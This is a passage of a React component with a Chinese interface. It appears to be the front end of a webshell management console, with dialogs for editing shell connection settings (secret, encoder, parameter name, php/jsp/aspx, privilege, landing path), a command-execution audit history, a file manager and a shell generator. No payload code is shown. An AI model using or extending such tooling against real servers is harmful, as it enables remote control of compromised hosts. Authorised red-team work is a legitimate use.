                    <Select value={editForm.method} onValueChange={(v) => setEditForm({ ...editForm, method: v })}>
                      <SelectTrigger>
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="POST">POST</SelectItem>
                        <SelectItem value="GET">GET</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                  <div className="space-y-1.5">
                    <Label>编码</Label>
                    <Select value={editForm.encoding} onValueChange={(v) => setEditForm({ ...editForm, encoding: v })}>
                      <SelectTrigger>
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="raw">raw</SelectItem>
                        <SelectItem value="base64">base64</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                </div>
                <div className="space-y-1.5">
                  <Label>请求体模板{isSessionRow(edit) ? "（切回模板模式必填）" : "（留空不修改）"}</Label>
                  <Textarea
                    rows={3}
                    className="font-mono text-xs"
                    value={editForm.body_template}
                    onChange={(e) => setEditForm({ ...editForm, body_template: e.target.value })}
                    placeholder={editForm.encoding === "base64" ? "cmd={b64}" : "cmd={cmd}"}
                  />
                </div>
              </>
            ) : (
              <>
                <div className="grid grid-cols-2 gap-3">
                  <div className="space-y-1.5">
                    <Label>{editTypeMeta?.secret_label || "连接密钥（留空不修改）"}</Label>
                    <Input
                      value={editForm.secret}
                      onChange={(e) => setEditForm({ ...editForm, secret: e.target.value })}
                      placeholder="留空不修改"
                      className="font-mono text-xs"
                    />
                  </div>
                  <div className="space-y-1.5">
                    <Label>编码器</Label>
                    <Select value={editForm.encoder} onValueChange={(v) => setEditForm({ ...editForm, encoder: v })}>
                      <SelectTrigger>
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="auto">auto</SelectItem>
                        <SelectItem value="raw">raw</SelectItem>
                        <SelectItem value="base64">base64</SelectItem>
                        <SelectItem value="rot13">rot13</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                </div>
                <div className="grid grid-cols-2 gap-3">
                  <div className="space-y-1.5">
                    <Label>HTTP 参数名</Label>
                    <Input
                      value={editForm.param}
                      onChange={(e) => setEditForm({ ...editForm, param: e.target.value })}
                      className="font-mono text-xs"
                    />
                  </div>
                  <div className="space-y-1.5">
                    <Label>语言</Label>
                    <Input
                      value={editForm.lang}
                      onChange={(e) => setEditForm({ ...editForm, lang: e.target.value })}
                      placeholder="php / jsp / aspx"
                    />
                  </div>
                </div>
                <div className="space-y-1.5">
                  <Label>自定义 Headers（JSON 对象，可选）</Label>
                  <Textarea
                    rows={2}
                    className="font-mono text-xs"
                    value={editForm.headers}
                    onChange={(e) => setEditForm({ ...editForm, headers: e.target.value })}
                    placeholder='{"User-Agent":"..."}'
                  />
                </div>
                <div className="flex items-center gap-2">
                  <Checkbox
                    id="ws-edit-skip-probe"
                    checked={editForm.skip_probe}
                    onCheckedChange={(v) => setEditForm({ ...editForm, skip_probe: !!v })}
                  />
                  <Label htmlFor="ws-edit-skip-probe" className="font-normal text-sm">
                    连接参数变化时跳过探针（仅保存）
                  </Label>
                </div>
              </>
            )}
            <div className="grid grid-cols-2 gap-3">
              <div className="space-y-1.5">
                <Label>主机</Label>
                <Input value={editForm.host} onChange={(e) => setEditForm({ ...editForm, host: e.target.value })} />
              </div>
              <div className="space-y-1.5">
                <Label>类型</Label>
                <Input
                  value={editForm.kind}
                  onChange={(e) => setEditForm({ ...editForm, kind: e.target.value })}
                  placeholder="php / jsp / aspx"
                />
              </div>
              <div className="space-y-1.5">
                <Label>OS</Label>
                <Input value={editForm.os} onChange={(e) => setEditForm({ ...editForm, os: e.target.value })} />
              </div>
              <div className="space-y-1.5">
                <Label>权限</Label>
                <Input
                  value={editForm.privilege}
                  onChange={(e) => setEditForm({ ...editForm, privilege: e.target.value })}
                />
              </div>
            </div>
            <div className="space-y-1.5">
              <Label>落地路径</Label>
              <Input
                value={editForm.path}
                onChange={(e) => setEditForm({ ...editForm, path: e.target.value })}
                className="font-mono text-xs"
              />
            </div>
            <div className="space-y-1.5">
              <Label>备注</Label>
              <Input value={editForm.note} onChange={(e) => setEditForm({ ...editForm, note: e.target.value })} />
            </div>
          </div>
          <DialogFooter>
            <Button variant="outline" onClick={() => setEdit(null)}>
              取消
            </Button>
            <Button onClick={() => void saveEdit()} disabled={editSaving}>
              {editSaving ? "保存中…" : "保存"}
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* 审计 */}
      <Dialog open={!!audit} onOpenChange={(o) => !o && setAudit(null)}>
        <DialogContent className="sm:max-w-3xl">
          <DialogHeader>
            <DialogTitle>执行审计 / 历史</DialogTitle>
          </DialogHeader>
          <div className="max-h-[60vh] overflow-auto">
            <Table>
              <TableHeader>
                <TableRow>
                  <TableHead className="w-36">时间</TableHead>
                  <TableHead>命令</TableHead>
                  <TableHead className="w-24">状态</TableHead>
                  <TableHead className="w-20 text-right">耗时</TableHead>
                </TableRow>
              </TableHeader>
              <TableBody>
                {(audit ?? []).map((a) => (
                  <TableRow key={a.id}>
                    <TableCell className="text-xs">{a.at ? new Date(a.at).toLocaleString("zh-CN") : "—"}</TableCell>
                    <TableCell className="max-w-0 font-mono text-xs">
                      <div className="truncate" title={a.command}>
                        {a.command}
                      </div>
                      {a.output && (
                        <pre className="mt-1 max-h-20 overflow-auto rounded bg-muted/30 p-1 text-[10px] whitespace-pre-wrap">
                          {a.output}
                        </pre>
                      )}
                    </TableCell>
                    <TableCell className={`text-xs ${a.ok === false ? "text-destructive" : ""}`}>
                      {a.ok === false ? "失败" : a.status || "ok"}
                    </TableCell>
                    <TableCell className="text-right font-mono text-[10px] text-muted-foreground">
                      {a.ms ? `${a.ms}ms` : "—"}
                    </TableCell>
                  </TableRow>
                ))}
                {(audit ?? []).length === 0 && (
                  <TableRow>
                    <TableCell colSpan={4} className="py-8 text-center text-sm text-muted-foreground">
                      暂无记录
                    </TableCell>
                  </TableRow>
                )}
              </TableBody>
            </Table>
          </div>
          <DialogFooter>
            <Button onClick={() => setAudit(null)}>关闭</Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      <WebshellFileManagerDialog shell={fileShell} open={!!fileShell} onOpenChange={(o) => !o && setFileShell(null)} />
      <WebshellGenerateDialog open={genOpen} onOpenChange={setGenOpen} />
    </div>
  );
}
